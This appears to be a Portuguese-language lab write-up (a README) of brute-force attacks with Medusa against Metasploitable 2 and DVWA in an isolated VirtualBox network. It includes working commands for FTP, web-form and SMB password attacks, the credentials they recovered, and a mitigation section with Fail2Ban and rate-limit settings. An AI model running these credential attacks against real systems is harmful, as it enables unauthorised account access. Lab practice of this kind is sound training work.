🔓 Desafio Kali Linux + Medusa - Ataques de Força Bruta

**Projeto prático demonstrando ataques simulados de força bruta com Medusa em ambiente controlado (Metasploitable 2 + DVWA).**

[![Status](https://img.shields.io/badge/status-completo-brightgreen.svg)]()

## 🖥️ Ambiente Configurado

### VirtualBox (2 VMs em Rede Host-Only)

Kali Linux (Atacante): 192.168.56.102
Metasploitable 2 (Alvo): 192.168.56.101
Rede: vboxnet0 (192.168.56.0/24)
------------------------------------------------------------------------------------------------------------------------------------------------------------------
## 🎯 Cenários de Ataque Testados

### 1️⃣ FTP Brute Force (Porta 21)
**Credenciais encontradas:** `msfadmin:msfadmin`

```bash
# Wordlists usadas
echo -e "users\nmsfadmin\nadmin\nroot" > users.txt
# msfadmin
# users
# admin
# root

echo -e "123456\npassword\nqwerty\nmsfadmin" > pass.txt
# msfadmin
# password
# 123456
# qwerty
------------------------------------------------------------------------------------------------------------------------------------------------------------------
# Ataque executado
medusa -h 192.168.56.101 -U wordlists/users.txt -P wordlists/passwords.txt -M ftp -t 8

Resultado:
SUCCESS: 192.168.56.101:21 ftp - login: msfadmin password: msfadmin
------------------------------------------------------------------------------------------------------------------------------------------------------------------
2️⃣ DVWA Web Login (http://192.168.56.101/dvwa)
DVWA Security: Low

medusa -h 192.168.56.101 -u admin -P wordlists/passwords.txt -M http \
  -m DIR:/dvwa/login.php \
  -m FORM:"username=^USER^&password=^PASS^&Login=Login" \
  -m DENY-SIGNAL:200 -t 10

Resultado: admin:password
------------------------------------------------------------------------------------------------------------------------------------------------------------------
3️⃣ SMB Password Spraying (Porta 445)
Usuários enumerados: msfadmin, user

# Enumeração inicial
nmap -p 445 --script smb-enum-users 192.168.56.101

# Password spraying (mesma senha, múltiplos usuários)
medusa -h 192.168.56.101 -U wordlists/users.txt -p msfadmin -M smbnt

# Ou com arquivo de credenciais
medusa -h 192.168.56.101 -C wordlists/creds.txt -M smbnt

Resultado:
SUCCESS: 192.168.56.101:445 smbnt - login: msfadmin password: msfadmin
------------------------------------------------------------------------------------------------------------------------------------------------------------------
📊 Wordlists Criadas

wordlists/
├── users.txt (5 usuários comuns)
├── passwords.txt (10 senhas comuns)  
├── creds.txt (formato user:pass)
└── rockyou_small.txt (1000 senhas)
------------------------------------------------------------------------------------------------------------------------------------------------------------------
🛡️ Medidas de Mitigação

Ataque: FTP Brute Force - Web Forms - SMB Spraying - Geral
Prevenção: Rate Limiting - CAPTCHA + Lockout - Account Lockout - MFA + Senhas Fortes
Implementação: iptables -A INPUT -p tcp --dport 21 -m limit --limit 3/min -j ACCEPT - Fail2Ban, reCAPTCHA - 5 tentativas → 30min bloqueio - Autenticação 2 fatores
------------------------------------------------------------------------------------------------------------------------------------------------------------------
Config Fail2Ban (Proteção Automática)

# /etc/fail2ban/jail.local
[ftp]
enabled = true
port = ftp,ftp-data
logpath = /var/log/vsftpd.log
maxretry = 3

[samba]
enabled = true
port = 445
logpath = /var/log/samba/log.smbd
------------------------------------------------------------------------------------------------------------------------------------------------------------------
💡 Reflexões do Aprendizado
Velocidade: Medusa é extremamente rápida (16+ threads)

Modular: Suporta 20+ protocolos (ftp, smb, http, ssh, etc)

Wordlists: Qualidade > Quantidade (rockyou.txt é rei)

Ética: Só em ambientes controlados! 🚨

📄 Licença
MIT License - Use para fins educacionais apenas.
